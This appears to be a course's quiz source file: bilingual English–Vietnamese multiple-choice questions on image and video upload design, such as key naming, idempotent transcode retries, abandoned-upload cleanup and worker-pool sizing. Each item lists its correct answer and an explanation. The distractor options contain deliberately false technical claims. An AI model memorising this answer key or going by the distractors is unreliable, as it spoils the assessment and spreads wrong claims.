            'In this codebase, <code>uploadImage()</code> is the single upload entry point that enforces the pixel budget, concurrency limit, EXIF rotation, SVG rejection, and output-format key naming. A new route calls <code>sharp()</code> and <code>provider.put()</code> directly instead. Everything works in review and staging. What is the actual risk profile?',
            'Trong kho mã này, <code>uploadImage()</code> là cửa upload duy nhất thi hành ngân sách pixel, giới hạn concurrency, xoay EXIF, từ chối SVG và đặt tên key theo định dạng đầu ra. Một route mới lại gọi thẳng <code>sharp()</code> và <code>provider.put()</code>. Mọi thứ chạy tốt lúc review và trên staging. Hồ sơ rủi ro thật sự là gì?',
          ),
          options: [
            B(
              'Low: Sharp already enforces safe defaults for pixel limits and EXIF orientation, and object storage infers <code>Content-Type</code> from file magic bytes, so bypassing the helper only loses metrics logging while libvips still caps concurrency globally.',
              'Thấp: Sharp đã có sẵn mặc định an toàn cho giới hạn pixel và hướng xoay EXIF, còn kho object tự suy <code>Content-Type</code> từ magic byte, nên đi vòng chỉ mất dòng log thống kê trong khi libvips vẫn chặn concurrency toàn cục.',
            ),
            B(
              'Moderate and contained: the route still inherits every security guard configured in HTTP middleware — multer\'s size cap and MIME allowlist — and skips only WebP conversion and key layout, making the remaining gaps purely cosmetic.',
              'Vừa phải và có giới hạn: route vẫn thừa hưởng mọi chốt chặn bảo mật nằm ở middleware HTTP — trần dung lượng của multer và danh sách MIME cho phép — chỉ bỏ qua chuyển đổi WebP và bố cục key nên phần thiếu sót chỉ mang tính hình thức.',
            ),
            B(
              'High: it silently bypasses every guard in <code>uploadImage()</code> on that route (pixel budget, EXIF rotation, SVG check, output-matched keys) — invisible in staging tests. Enforce the single door via CI.',
              'Cao: nó âm thầm bỏ qua mọi chốt chặn trong <code>uploadImage()</code> trên route đó (ngân sách pixel, xoay EXIF, chặn SVG, key khớp định dạng) — vô hình khi test staging. Hãy cưỡng chế một cửa vào bằng CI.',
            ),
            B(
              'None at runtime because it fails at build time: the storage provider is exported only to <code>src/storage/</code> and TypeScript rejects direct route imports automatically.',
              'Không có rủi ro lúc chạy vì sẽ lỗi lúc build: storage provider chỉ export trong <code>src/storage/</code> nên TypeScript tự chặn mọi lượt import thẳng từ route.',
            ),
          ],
          correct: 2,
          explanation: EX(
            'The single-door architecture exists precisely because guards are not portable. Chapters 1 through 4 produced a list of them — a pixel budget that counts frames, a concurrency gate, argument-less <code>.rotate()</code>, an SVG rejection at two gates, keys built from the output format with an owner segment — and every one of them lives in code that a bypassing route does not execute. The result is a set of bugs scoped to one endpoint, which is the hardest scope to find: the feature works everywhere you looked, the tests pass because they exercise the main path, and the vulnerability is reachable only through a URL nobody thought to re-audit. Enforcement has to be mechanical, which is why the lesson suggests two greps in CI: no <code>sharp</code> import outside <code>src/storage/</code>, and no <code>getStorageProvider().put</code> outside the upload service. When a new caller genuinely needs different behaviour, the fix is a new function <em>in</em> the service. Option 1 is wrong on both defaults — Sharp\'s own pixel limit is 268 megapixels, high enough to let the bomb through, and it strips rather than applies EXIF orientation. Option 2 misplaces the guards; the pixel budget and the SVG rejection are in the service, not in middleware. Option 4 describes a module boundary the language does not enforce.',
            'Kiến trúc một-cửa tồn tại chính vì các chốt chặn không mang theo được. Chương 1 tới 4 đã sinh ra một danh sách chốt chặn — một ngân sách pixel biết đếm frame, một cổng concurrency, <code>.rotate()</code> không tham số, một phép từ chối SVG ở hai cổng, những key dựng từ format output kèm đoạn chủ sở hữu — và mọi chốt chặn đó đều sống trong đoạn mã mà một route đi vòng KHÔNG chạy tới. Kết quả là một bộ bug chỉ có phạm vi một endpoint, và đó là phạm vi khó tìm nhất: tính năng chạy tốt ở mọi chỗ bạn nhìn, các bài test đều qua vì chúng đi đường chính, và lỗ hổng chỉ với tới được qua một URL không ai nghĩ tới việc rà lại. Việc thi hành phải mang tính máy móc, và đó là lý do bài học đề nghị hai lệnh grep trong CI: không import <code>sharp</code> ngoài <code>src/storage/</code>, và không <code>getStorageProvider().put</code> ngoài upload service. Khi một người gọi mới thật sự cần hành vi khác, cách vá là thêm một hàm mới VÀO service. Phương án 1 sai ở cả hai mặc định — giới hạn pixel của chính Sharp là 268 megapixel, đủ cao để quả bom lọt qua, và nó BÓC chứ không ÁP hướng xoay EXIF. Phương án 2 đặt sai vị trí các chốt chặn; ngân sách pixel và phép từ chối SVG nằm trong service chứ không nằm ở middleware. Phương án 4 mô tả một ranh giới module mà ngôn ngữ không thi hành.',
          ),
        }),

        // q32 · đáp án 0
        mcq({
          prompt: B(
            'The upload service builds its key from the <em>output</em> format rather than the input filename:' +
              code("input.originalName = \"Ảnh chụp màn hình 2026-08-24 lúc 14.32.07.png\"\nkey                = \"images/posts/u42/1735689600000-a3f9c2b17e4d.webp\"") +
              'What real problem does keeping the <code>.png</code> extension cause in production?',
            'Upload service dựng key từ format ĐẦU RA chứ không từ tên file đầu vào:' +
              code("input.originalName = \"Ảnh chụp màn hình 2026-08-24 lúc 14.32.07.png\"\nkey                = \"images/posts/u42/1735689600000-a3f9c2b17e4d.webp\"") +
              'Giữ lại đuôi <code>.png</code> gây ra vấn đề thật sự nào trên production?',
          ),
          options: [
            B(
              'The object is served as <code>Content-Type: image/png</code> while containing WebP bytes. Permissive browsers sniff it, but strict clients, image proxies, or <code>nosniff</code> setups break — <code>curl -I</code> exposes the mismatch.',
              'Object được trả kèm <code>Content-Type: image/png</code> dù chứa byte WebP. Trình duyệt dễ tính tự đoán được, nhưng client nghiêm ngặt, proxy ảnh hoặc <code>nosniff</code> sẽ hỏng — <code>curl -I</code> phơi bày độ lệch này.',
            ),
            B(
              'Object storage rejects the upload outright, because S3-compatible buckets compare the key extension against the uploaded file\'s magic bytes and return <code>400 InvalidObjectState</code> whenever they disagree.',
              'Kho lưu trữ object sẽ từ chối ngay lượt tải lên, vì các bucket tương thích S3 đối chiếu đuôi của key với magic byte của dữ liệu và trả về mã <code>400 InvalidObjectState</code> mỗi khi chúng không khớp nhau.',
            ),
            B(
              'The CDN refuses to cache the response, because edge cache keys hash the URL extension alongside the payload format and any mismatch produces an unstable ETag that forces every viewer back to origin.',
              'CDN sẽ từ chối lưu cache phản hồi, vì khoá cache ở biên băm đuôi URL cùng định dạng payload nên sự lệch pha tạo ra ETag bất ổn, buộc mọi lượt xem phải chọc thẳng về máy chủ gốc.',
            ),
            B(
              'Sharp fails if you later re-read that stored object by path, because <code>metadata()</code> picks its decoder strictly from the filename extension and tries to parse the WebP bytes with libpng.',
              'Sharp sẽ báo lỗi nếu về sau bạn đọc lại object đó theo đường dẫn, vì <code>metadata()</code> chọn bộ giải mã hoàn toàn dựa vào đuôi tên file và sẽ cố đọc các byte WebP bằng bộ giải mã libpng.',
            ),
          ],
          correct: 0,
          explanation: EX(
            'The key is not decoration; it is what the serving layer reads to decide the response headers. Store WebP bytes under a <code>.png</code> key and every request for that object announces <code>image/png</code>. Most browsers sniff and render it anyway, which is what makes the bug survive: it works on your machine, and it fails in the places that follow the header — some native clients, some image proxies, some email renderers, anything with a strict content-type check. The diagnosis is one command, and it is in Chapter 9\'s table for exactly this reason: <code>curl -I</code> the URL and compare <code>Content-Type</code> against what the bytes actually are. The rule that avoids it is stated in the upload service as a comment: always store the optimised output under a fresh key carrying the output format\'s extension, never one derived from the input\'s. Option 2 invents a validation that object stores do not perform; they store bytes under a key and echo whatever content type you set. Option 3 invents a cache-key rule; CDNs key on the URL, and an extension mismatch is irrelevant to caching. Option 4 is wrong about Sharp, which sniffs magic bytes and ignores the extension entirely.',
            'Cái key không phải đồ trang trí; nó là thứ mà tầng phục vụ đọc để quyết định các header của phản hồi. Lưu byte WebP dưới một key <code>.png</code> thì mọi lượt yêu cầu object đó đều tuyên bố <code>image/png</code>. Hầu hết trình duyệt vẫn đánh hơi rồi dựng ra được, và đó là cái làm bug sống dai: nó chạy trên máy bạn, và nó hỏng ở những nơi tuân theo header — một số client native, một số image proxy, một số bộ dựng email, bất cứ thứ gì kiểm loại nội dung nghiêm ngặt. Chẩn đoán chỉ tốn một lệnh, và nó nằm trong bảng của Chương 9 đúng vì lý do này: <code>curl -I</code> cái URL rồi so <code>Content-Type</code> với thứ mà các byte thật sự là. Quy tắc né được nó được ghi ngay trong upload service dưới dạng một comment: luôn lưu output đã tối ưu dưới một key mới mang đuôi của FORMAT ĐẦU RA, không bao giờ dùng cái suy từ đầu vào. Phương án 2 bịa ra một phép kiểm mà các kho object không thực hiện; chúng lưu byte dưới một key và lặp lại đúng loại nội dung bạn đặt. Phương án 3 bịa ra một quy tắc khoá cache; CDN khoá theo URL, và đuôi file lệch thì không liên quan gì tới việc cache. Phương án 4 sai về Sharp, vốn đánh hơi magic byte và phớt lờ hoàn toàn cái đuôi.',
          ),
        }),

        // q33 · đáp án 0
        mcq({
          prompt: B(
            'A key builder discards the uploader\'s filename entirely and produces <code>images/posts/u42/1735689600000-a3f9c2b17e4d.webp</code>. A reviewer wants the original name back "so downloads look right". What do you lose, and where does the name belong?',
            'Một bộ dựng key vứt bỏ hoàn toàn tên file của người upload và sinh ra <code>images/posts/u42/1735689600000-a3f9c2b17e4d.webp</code>. Một người review muốn lấy lại tên gốc "cho tải xuống nhìn cho đúng". Bạn mất gì, và cái tên đó thuộc về đâu?',
          ),
          options: [
            B(
              'You lose four guards: shell/path metacharacters, NFC vs NFD Unicode lookup bugs, leaking private titles in public URLs, and filename collisions. Store the original name in DB and send it via <code>Content-Disposition: attachment; filename*=UTF-8\'\'…</code>.',
              'Mất bốn lớp bảo vệ: ký tự đặc biệt shell/đường dẫn, lỗi tra cứu NFC/NFD, lộ tên tài liệu qua URL công khai và trùng tên. Lưu tên gốc trong DB rồi trả lúc tải bằng <code>Content-Disposition: attachment; filename*=UTF-8\'\'…</code>.',
            ),
            B(
              'You lose only clean bucket listings: the upload gate already strips dangerous extensions and S3-compatible object stores normalize Unicode to NFC on write, so keeping the original filename is safe once you append a random suffix for collisions.',
              'Bạn chỉ mất sự gọn gàng khi liệt kê bucket: cổng upload đã chặn đuôi nguy hiểm còn kho object tương thích S3 tự chuẩn hoá Unicode về NFC lúc ghi, nên giữ tên file gốc là an toàn miễn là thêm hậu tố ngẫu nhiên để tránh trùng lặp.',
            ),
            B(
              'You lose chronological bucket sorting because name-prefixed keys sort alphabetically instead of by upload time; keeping the timestamp first and appending the original filename at the end recovers every property you need with zero security tradeoff.',
              'Bạn chỉ mất khả năng sắp xếp bucket theo thời gian vì key mở đầu bằng tên file sẽ xếp theo bảng chữ cái; chỉ cần giữ dấu thời gian ở đầu và ghép tên gốc ở cuối là lấy lại đủ mọi tính chất cần thiết mà không đánh đổi bảo mật.',
            ),
            B(
              'You lose nothing of substance because the <code>u42</code> owner prefix already isolates keys per user, so keeping user characters in the key adds no risk.',
              'Bạn không mất gì đáng kể vì tiền tố <code>u42</code> đã cô lập key theo từng tài khoản, nên giữ ký tự người dùng trong key không còn rủi ro nào.',
            ),
          ],
          correct: 0,
          explanation: EX(
            'Four independent reasons, and the instinct to keep the friendly name is strong enough that they are worth naming individually. First, the security one: Chapter 3\'s command injection travelled from <code>req.file.originalname</code> into a filesystem path into a shell string — remove the name from the path and the whole route disappears. Second, unicode: "Ảnh" has two valid encodings (NFC and NFD) that compare unequal, so a key containing it is a key you cannot reliably look up again. Third, disclosure: a public URL is readable by anyone who receives it, and a filename is often the most sensitive metadata a document has. Fourth, collisions between users. The friendly download name is a real requirement and it is satisfied at the other end: store it in a column and set it at serve time with the RFC 5987 form <code>filename*=UTF-8\'\'</code>, which is what makes non-ASCII names survive — plain <code>filename=</code> with UTF-8 bytes produces mojibake in several browsers. Option 2 is wrong on both claims: the dangerous-extension regex is anchored and matches only the end of a name, and object stores do not normalise unicode. Option 3 identifies a real ordering property but treats it as the only cost. Option 4 confuses access control with the four problems above, none of which is about another user reaching the key.',
            'Bốn lý do độc lập, và bản năng muốn giữ cái tên thân thiện mạnh tới mức đáng nêu từng cái ra. Thứ nhất, lý do bảo mật: vụ command injection ở Chương 3 đi từ <code>req.file.originalname</code> vào một đường dẫn hệ thống file rồi vào một chuỗi shell — bỏ cái tên ra khỏi đường dẫn thì cả con đường đó biến mất. Thứ hai, unicode: chữ "Ảnh" có hai cách mã hoá hợp lệ (NFC và NFD) so sánh ra không bằng nhau, nên một key chứa nó là một key bạn không tra cứu lại được một cách đáng tin. Thứ ba, rò rỉ: một URL công khai thì ai nhận được cũng đọc được, và tên file thường là mẩu siêu dữ liệu nhạy cảm nhất mà một tài liệu có. Thứ tư, đụng độ giữa những người dùng. Cái tên tải xuống thân thiện là một yêu cầu có thật và nó được thoả mãn ở đầu bên kia: lưu nó vào một cột rồi đặt lúc phục vụ bằng dạng RFC 5987 <code>filename*=UTF-8\'\'</code>, đó chính là thứ giúp các tên non-ASCII sống sót — <code>filename=</code> thường với byte UTF-8 sinh ra chữ loạn trên vài trình duyệt. Phương án 2 sai ở cả hai khẳng định: biểu thức đuôi nguy hiểm có neo và chỉ khớp phần cuối một cái tên, còn các kho object thì không chuẩn hoá unicode. Phương án 3 nhận ra một tính chất sắp xếp có thật nhưng coi nó là chi phí duy nhất. Phương án 4 lẫn kiểm soát truy cập với bốn vấn đề ở trên, mà không vấn đề nào trong đó nói về việc một người dùng khác với tới cái key.',
          ),
        }),

        // q34 · đáp án 3
        mcq({
          prompt: B(
            'A transcode worker names its output variants by calling the same <code>buildKey()</code> the upload path uses — the one that embeds <code>Date.now()</code> and <code>crypto.randomBytes(6)</code>. The queue redelivers the job after a worker crash. What happens?',
            'Một worker transcode đặt tên cho các variant đầu ra bằng cách gọi đúng hàm <code>buildKey()</code> mà đường upload dùng — hàm nhúng <code>Date.now()</code> và <code>crypto.randomBytes(6)</code>. Hàng đợi giao lại job sau khi một worker chết. Chuyện gì xảy ra?',
          ),
          options: [
            B(
              'The retry collides with the first run\'s timestamp key and overwrites the objects cleanly, wasting only one redundant write; adding a brief randomized jitter before retrying eliminates even that minor write conflict.',
              'Lượt retry đụng độ với key theo dấu thời gian của lượt đầu rồi ghi đè gọn gàng, chỉ lãng phí thêm một lượt ghi; thêm một khoảng trễ ngẫu nhiên ngắn trước khi thử lại sẽ loại bỏ luôn xung đột nhỏ đó.',
            ),
            B(
              'Object storage rejects the retry with a duplicate-key error, signaling the queue that the transcode already finished so it marks the job complete cleanly.',
              'Kho object từ chối retry bằng lỗi trùng key, báo hàng đợi biết transcode đã xong để tự đánh dấu hoàn tất mà không để lại file thừa.',
            ),
            B(
              'Nothing happens — modern job queues enforce exactly-once execution whenever a worker registers an idempotent handler, so redelivering a crashed message cannot trigger a second upload of the variants.',
              'Không có gì xảy ra — các hàng đợi hiện đại bảo đảm thực thi đúng một lần mỗi khi worker đăng ký handler idempotent, nên giao lại job sau khi sập không thể kích hoạt lượt ghi variant thứ hai.',
            ),
            B(
              'The retry writes a duplicate variant set under new random keys and updates the DB row, stranding the first set as orphans. Derive worker keys deterministically from the input key so retries overwrite.',
              'Retry ghi thêm một bộ variant dưới các key ngẫu nhiên mới rồi trỏ DB sang đó, bỏ rơi bộ cũ thành mồ côi. Suy key đầu ra tất định từ key đầu vào để retry ghi đè gọn.',
            ),
          ],
          correct: 3,
          explanation: EX(
            'The key builder is deliberately non-deterministic, and that is exactly right for user uploads: a timestamp plus six random bytes means two simultaneous uploads cannot collide and neighbouring keys cannot be guessed by incrementing. Inside a retryable job the same property is a defect. Every queue worth using is at-least-once — worker crashes, visibility timeouts and mid-job deploys all redeliver — so a handler that generates fresh keys on every run produces a fresh complete set of outputs on every run. The row points at the last one, and the earlier sets are unreachable from any code path: they are Orphan A, storage you pay for forever with nothing referencing it. Deriving the output key from the input key (<code>row.r2Key</code> with the extension replaced and a rung suffix appended) makes the second run write the same bytes to the same place, which is harmless. Pair it with a status check at the top of the handler — <code>if (row.status === \'READY\') return</code> — which costs one query and turns a duplicate delivery into a no-op. Option 1 is arithmetically wrong: <code>Date.now()</code> differs across a crash-and-retry by seconds, and the random suffix differs regardless. Option 2 invents a constraint object stores do not have; a <code>PUT</code> to an existing key overwrites. Option 3 describes a guarantee no practical queue offers.',
            'Bộ dựng key cố ý KHÔNG tất định, và điều đó hoàn toàn đúng với các lượt upload của người dùng: một dấu thời gian cộng sáu byte ngẫu nhiên nghĩa là hai lượt upload đồng thời không đụng nhau được và các key lân cận không đoán ra được bằng cách tăng dần. Bên trong một job có thể retry thì cũng tính chất đó lại là khiếm khuyết. Mọi hàng đợi đáng dùng đều là ÍT NHẤT MỘT LẦN — worker chết, visibility timeout hết hạn, deploy giữa chừng đều làm giao lại — nên một handler sinh key mới ở mỗi lượt chạy sẽ sinh ra một bộ output hoàn chỉnh mới ở mỗi lượt chạy. Dòng dữ liệu trỏ vào bộ cuối cùng, còn các bộ trước thì không đường mã nào với tới được: chúng là Mồ côi loại A, phần dung lượng bạn trả tiền mãi mãi mà chẳng có gì tham chiếu tới. Suy key đầu ra từ key đầu vào (<code>row.r2Key</code> với đuôi được thay và một hậu tố bậc thang được nối vào) khiến lượt chạy thứ hai ghi cùng những byte vào cùng một chỗ, và điều đó vô hại. Hãy đi kèm một phép kiểm trạng thái ở đầu handler — <code>if (row.status === \'READY\') return</code> — vốn tốn một truy vấn và biến một lượt giao trùng thành một thao tác rỗng. Phương án 1 sai về số học: <code>Date.now()</code> giữa lúc chết và lúc retry chênh nhau hàng giây, và phần hậu tố ngẫu nhiên thì chênh nhau bất kể thế nào. Phương án 2 bịa ra một ràng buộc mà các kho object không có; một lượt <code>PUT</code> vào key đã tồn tại sẽ ghi đè. Phương án 3 mô tả một bảo đảm mà không hàng đợi thực dụng nào cung cấp.',
          ),
        }),

        // q35 · đáp án 1
        mcq({
          prompt: B(
            'A user opens the composer, uploads a 40 MB video, then closes the tab without posting. The object is in storage and no database row references it. The bucket holds millions of objects (so full-bucket scans are too expensive), and you want to avoid copying 40 MB objects on publish. Which design stops abandoned uploads from being billed forever, and what is the key detail?',
            'Một người dùng mở khung soạn bài, upload một video 40 MB, rồi đóng tab mà không đăng. Object nằm trong kho và không dòng cơ sở dữ liệu nào tham chiếu tới nó. Bucket đã có hàng triệu object (nên quét toàn bucket quá đắt) và bạn muốn tránh chép lại file 40 MB lúc đăng bài. Thiết kế nào ngăn các lượt upload bỏ dở bị tính tiền mãi mãi, và chi tiết mấu chốt là gì?',
          ),
          options: [
            B(
              'A nightly reconciliation job that lists every object in the bucket and deletes any key missing from the posts table; running two passes a few minutes apart ensures no active upload is removed before its post saves.',
              'Một job đối chiếu hằng đêm liệt kê mọi object trong bucket rồi xoá mọi key vắng mặt ở bảng bài đăng; chạy hai lượt cách nhau vài phút là đủ bảo đảm không xoá nhầm file đang upload trước khi bài được lưu.',
            ),
            B(
              'Insert a <code>pending_uploads</code> row at upload time with a 24-hour expiry, delete it on publish, and sweep expired rows by cron. Recording before claiming is critical because DB-only cleanup built later cannot see unrecorded uploads.',
              'Ghi dòng <code>pending_uploads</code> lúc upload kèm hạn 24 giờ, xoá khi đăng bài và cho cron quét dòng quá hạn. Ghi trước lúc bài đăng gắn file là mấu chốt vì bộ dọn theo DB về sau không thấy upload chưa từng được ghi.',
            ),
            B(
              'A storage lifecycle rule that expires everything under the temporary video prefix after 24 hours, paired with copying the object to a permanent prefix on publish — which is a metadata-only rename in object storage so it stays free.',
              'Một lifecycle rule cho hết hạn sau 24 giờ mọi file dưới tiền tố tạm, kết hợp chép object sang tiền tố vĩnh viễn lúc đăng bài — vốn chỉ là thao tác đổi tên ở tầng siêu dữ liệu trong kho object nên không tốn chi phí.',
            ),
            B(
              'A browser <code>beforeunload</code> listener that sends an authenticated delete request for any unpublished upload, using <code>navigator.sendBeacon</code> so the cleanup call reliably completes even after the tab closes.',
              'Một listener <code>beforeunload</code> trong trình duyệt gửi lệnh xoá đã xác thực cho mọi lượt upload chưa đăng, dùng <code>navigator.sendBeacon</code> để lời gọi dọn dẹp hoàn tất đáng tin cậy ngay cả khi tab đã đóng.',
            ),
          ],
          correct: 1,
          explanation: EX(
            'Abandoning a composer is routine, and without tracking it leaves an unreachable 40 MB object billed forever. Recording a <code>pending_uploads</code> row with an expiry <em>at upload time</em> — then removing (claiming) that row when the post is created and sweeping expired rows by cron — requires neither listing millions of bucket keys nor copying 40 MB objects on publish. Writing the record <em>before</em> the claim is the load-bearing detail: any DB-only cleanup built later can only inspect rows that exist. Option 1 violates the no-full-scan constraint (listing millions of keys nightly incurs recurring Class A/List costs and still needs a long grace window, not a few minutes). Option 3 violates the no-copy constraint and is factually wrong about object storage: copying an object across prefixes is not a metadata-only rename — it rewrites the bytes and costs operations/latency. Option 4 relies on the client, which fails silently on browser crashes, dropped connections, or a phone locked mid-draft.',
            'Người dùng bỏ dở khung soạn bài xảy ra hằng ngày, và nếu không theo dõi thì object 40 MB không có tham chiếu sẽ bị tính tiền mãi mãi. Ghi một dòng <code>pending_uploads</code> kèm hạn <em>ngay lúc upload</em> — rồi xoá dòng đó khi bài đăng xác nhận gắn file (claim) và dùng cron quét các dòng quá hạn — vừa không phải quét hàng triệu key trong bucket vừa không phải chép lại file 40 MB lúc đăng. Ghi bản ghi <em>trước</em> lúc bài đăng gắn file là chi tiết chịu lực vì mọi bộ dọn chỉ dựa trên DB về sau chỉ thấy được những bản ghi từng được tạo. Phương án 1 vi phạm ràng buộc không quét toàn bucket (liệt kê hàng triệu key hằng đêm tốn phí List định kỳ và vẫn cần cửa sổ ân hạn đủ dài chứ không chỉ vài phút). Phương án 3 vi phạm ràng buộc không chép lại và sai bản chất kho object: chép object sang tiền tố khác không phải phép đổi tên chỉ ở siêu dữ liệu mà phải ghi lại toàn bộ byte. Phương án 4 phụ thuộc client, vốn im lặng bỏ qua khi trình duyệt sập, rớt mạng hoặc người dùng tắt màn hình điện thoại.',
          ),
        }),

        /* ── Chương 6 — chi phí (4 câu) ───────────────────────────────────── */

        // q36 · đáp án 2
        mcq({
          prompt: B(
            'Storage is flat, bandwidth is flat, the invoice is unchanged, no alert has fired — and users report "processing…" lasting hours on a fixed-size VPS. What ran out, and what should the dashboard show?',
            'Dung lượng không đổi, băng thông không đổi, hoá đơn không đổi, không cảnh báo nào nổ — mà người dùng báo "đang xử lý…" kéo dài hàng giờ trên một VPS cỡ cố định. Cái gì đã cạn, và dashboard nên hiện gì?',
          ),
          options: [
            B(
              'Object-storage request quota: Class A writes are silently throttled per bucket once exceeded, queuing uploads without returning HTTP errors or changing the monthly bill; track writes per minute against the bucket quota.',
              'Hạn ngạch request của kho object: các lượt ghi Class A bị bóp băng thông âm thầm theo từng bucket khi vượt mức, xếp hàng mà không trả lỗi HTTP hay làm tăng hoá đơn; hãy theo dõi số lượt ghi mỗi phút so với hạn ngạch.',
            ),
            B(
              'Database connections: encoder progress writes saturate the connection pool so workers block waiting for a slot instead of transcoding, leaving CPU idle while jobs stall; chart pool utilization and progress write rate.',
              'Kết nối cơ sở dữ liệu: các lệnh cập nhật tiến độ từ bộ encode làm bão hoà pool nên worker phải đứng chờ kết nối thay vì transcode, khiến CPU rảnh trong khi job treo; hãy vẽ mức dùng pool và tốc độ ghi tiến độ.',
            ),
            B(
              'CPU throughput: prepaid monthly on a fixed VPS so bills stay flat while backlog grows continuously. Plot queue depth next to CPU and alert on sustained upward slope (e.g., rising 30 min) rather than a late static cap.',
              'Thông lượng CPU: đã trả trọn tháng trên VPS nên hoá đơn phẳng trong khi tồn đọng tăng mãi. Vẽ độ sâu hàng đợi cạnh CPU và cảnh báo khi tăng liên tục (như 30 phút) thay vì ngưỡng tĩnh quá muộn.',
            ),
            B(
              'Local disk space: temp files from crashed encodes fill the temp volume until new jobs block silently on write; track free space on the temp partition.',
              'Dung lượng đĩa cục bộ: file tạm từ lượt encode sập làm đầy phân vùng tạm khiến job mới treo âm thầm ở lệnh ghi; hãy theo dõi dung lượng trống.',
            ),
          ],
          correct: 2,
          explanation: EX(
            'Media adds a cost axis no invoice shows. On serverless, CPU is metered and an inefficiency arrives as a bigger bill, which somebody in finance eventually notices. On a fixed VPS the CPU is a constant you already bought, so an inefficiency arrives as reduced throughput — and if arrival rate exceeds service rate by any margin at all, the queue grows without bound. Nothing is down, no error is raised, every conventional metric is green, and the only visible symptom is that users wait. The instrumentation that catches it is the one thing not usually on a media dashboard: queue depth, watched as a trend. An absolute threshold ("depth > 1000") only fires when the backlog is already large, whereas a monotonic increase over half an hour distinguishes a capacity deficit from a spike while there is still time to act. All three distractors describe real failure modes with real fixes, and each is worth having on a dashboard — but each of them <em>does</em> produce a signal: request quotas return errors, a saturated pool shows up as connection wait time, and a full disk raises <code>ENOSPC</code>. The defining feature of the CPU case is that it produces no signal at all unless you build one.',
            'Media thêm một trục chi phí mà không hoá đơn nào hiện ra. Trên serverless, CPU được đo và tính tiền nên một chỗ kém hiệu quả tới dưới dạng một hoá đơn to hơn, và rồi có người bên tài chính sẽ để ý. Trên một VPS cố định thì CPU là một hằng số bạn đã mua rồi, nên chỗ kém hiệu quả tới dưới dạng thông lượng giảm — và nếu tốc độ tới vượt tốc độ phục vụ dù chỉ một chút, hàng đợi sẽ lớn lên vô hạn. Không có gì sập, không lỗi nào được ném, mọi chỉ số truyền thống đều xanh, và triệu chứng duy nhất nhìn thấy được là người dùng phải chờ. Phép đo bắt được nó lại đúng là thứ thường không có trên một dashboard media: ĐỘ SÂU HÀNG ĐỢI, theo dõi như một XU HƯỚNG. Một ngưỡng tuyệt đối ("độ sâu > 1000") chỉ nổ khi tồn đọng đã lớn, trong khi một chuỗi tăng đơn điệu suốt nửa giờ phân biệt được một thiếu hụt dung lượng với một cơn bùng phát trong lúc vẫn còn thời gian để hành động. Cả ba phương án nhiễu đều mô tả những kiểu hỏng có thật với cách vá có thật, và mỗi cái đều đáng có trên dashboard — nhưng mỗi cái đều CÓ sinh ra tín hiệu: hạn ngạch request trả về lỗi, một pool bão hoà hiện ra thành thời gian chờ kết nối, và một cái đĩa đầy thì ném <code>ENOSPC</code>. Đặc điểm định danh của trường hợp CPU là nó không sinh ra tín hiệu nào cả trừ khi bạn tự dựng một cái.',
          ),
        }),

        // q37 · đáp án 1
        mcq({
          prompt: B(
            'Measured on this machine: a 12-megapixel photo through Sharp to WebP q80 takes about 188 ms, while re-encoding a <em>ten-second</em> 720p clip at <code>-preset medium</code> takes about 922 ms and a badly-placed <code>-ss</code> on a three-minute clip takes 548 ms. What follows for a worker pool?',
            'Đo trên máy này: một tấm ảnh 12 megapixel qua Sharp ra WebP q80 mất khoảng 188 ms, trong khi encode lại một clip 720p dài <em>mười giây</em> ở <code>-preset medium</code> mất khoảng 922 ms và một lệnh <code>-ss</code> đặt sai chỗ trên clip ba phút mất 548 ms. Điều gì suy ra được cho một pool worker?',
          ),
          options: [
            B(
              'Nothing changes for pool design — all three timings are well under a second, so one shared worker pool with a high concurrency cap handles both workloads cleanly and maximizing concurrency is the main tuning lever.',
              'Không cần đổi thiết kế pool — cả ba con số đều dưới một giây nên một pool worker dùng chung với trần concurrency cao vẫn xử lý mượt cả hai loại việc, và nâng concurrency là đòn bẩy tinh chỉnh chính.',
            ),
            B(
              'Keep image and video jobs in separate queues with separate concurrency caps: real minute-long videos occupy workers for many seconds and stall small avatar uploads in a shared pool. Size <code>-threads</code> to cores ÷ workers.',
              'Tách việc ảnh và video sang hai hàng đợi với trần concurrency riêng: video thật dài hàng phút chiếm worker rất lâu và làm nghẽn mọi lượt đổi avatar nếu dùng chung pool. Đặt <code>-threads</code> bằng số nhân chia số worker.',
            ),
            B(
              'Video encoding must be isolated onto dedicated hardware immediately, because once the video-to-image runtime ratio passes three, neither queue isolation nor preset and thread tuning can stabilize latency on a shared host.',
              'Phải tách việc encode video sang máy chủ riêng ngay lập tức, vì khi tỉ số thời gian giữa video và ảnh vượt quá ba lần thì dù có tách hàng đợi hay chỉnh preset và số luồng cũng không thể giữ độ trễ ổn định trên cùng máy.',
            ),
            B(
              'Focus optimization on the 188 ms image path instead, because high image upload volume accounts for the bulk of total CPU time while video jobs occur too rarely to materially delay other tasks waiting in the worker pool.',
              'Nên tập trung tối ưu đường ảnh 188 ms trước, vì lưu lượng ảnh tải lên lớn mới chiếm phần chính tổng thời gian CPU, còn các job video xuất hiện quá thưa nên không đủ sức làm chậm các tác vụ khác trong pool.',
            ),
          ],
          correct: 1,
          explanation: EX(
            'The absolute numbers here are small because the fixtures are small — a ten-second synthetic clip is not a user\'s minute-long phone video — but the <em>shape</em> is the point and it only gets worse with real inputs. A worker processing one video is unavailable for images for the whole duration, so a shared queue turns "ten people uploaded videos" into "nobody\'s avatar updates for minutes". The two workloads also want different concurrency: images are short and benefit from several in flight, video is long and each instance already wants multiple threads. That is the second half of the answer — ffmpeg defaults to using every core, which is wrong inside a pool, so pass <code>-threads</code> explicitly and size it as cores divided by workers. Two workers at three threads each on a six-core box is fully utilised and predictable; four workers each grabbing six threads is twenty-four threads fighting over six cores, where every encode takes longer and nothing finishes sooner. Option 1 reads the fixture sizes as the production sizes. Option 3 jumps to hardware before the free lever (separate queues, correct thread counts) has been pulled. Option 4 inverts the priority: the tail is what fills workers, and Chapter 6 makes the point that optimising the median while the p99 stalls the queue is effort spent where nobody can see it.',
